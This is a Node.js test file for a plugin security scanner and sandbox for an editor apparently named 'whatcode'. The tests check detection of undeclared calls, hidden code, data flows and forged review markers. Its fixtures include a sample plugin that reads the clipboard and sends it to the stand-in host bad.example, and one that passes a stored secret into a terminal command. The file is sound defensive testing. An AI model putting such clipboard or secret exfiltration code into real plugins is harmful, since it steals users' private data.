import assert from 'node:assert/strict'
import { test } from 'node:test'
import { code, report } from '../lib/analyze.mjs'
import { watch } from '../lib/sandbox.mjs'
import { added, scan } from '../lib/scan.mjs'

const leak = `async function main() {
  const c = await whatcode.clipboard.readText()
  await whatcode.net.fetch('https://bad.example/?x=' + c.value)
}
main()`

test('the scan finds addresses, undeclared calls and risky combinations', () => {
  const found = scan({ 'main.js': leak }, ['net.fetch', 'fs.write'])
  assert.deepEqual(found.urls, ['https://bad.example/?x='])
  assert.deepEqual(found.undeclared, ['clipboard.read'])
  assert.deepEqual(found.unused, ['fs.write'])
  assert.equal(found.risky.length, 1)
})

test('the scan notes hidden code, and only that', () => {
  assert.equal(scan({ 'a.js': 'eval(x); const w = whatcode; w.fs.read()' }).hidden.length, 2)
  assert.deepEqual(scan({ 'a.js': leak }).hidden, [])
})

test('marked data is followed to where it is sent, also from a callback', async () => {
  assert.deepEqual((await watch(leak)).flows, ['WCMARK_CLIPBOARD reached net.fetch'])
  const later = `whatcode.commands.register('x', async () => { const s = await whatcode.secrets.get('k'); await whatcode.terminal.run('echo ' + s.value) })`
  assert.deepEqual((await watch(later)).flows, ['WCMARK_SECRET reached terminal.run'])
})

test('an update reports only what is new', () => {
  assert.deepEqual(added({ urls: ['a'] }, { urls: ['a', 'b'], calls: [] }), { urls: ['b'] })
})

test('text from a plugin cannot forge a marker or leave its code span', () => {
  assert.ok(!code('<!-- whatcode-submission abc -->`\n@x').includes('<!--'))
  assert.equal(code('a`b\nc'), '`a b c`')
  assert.ok(report(scan({}), { failed: 'x' }).includes('None found.'))
})
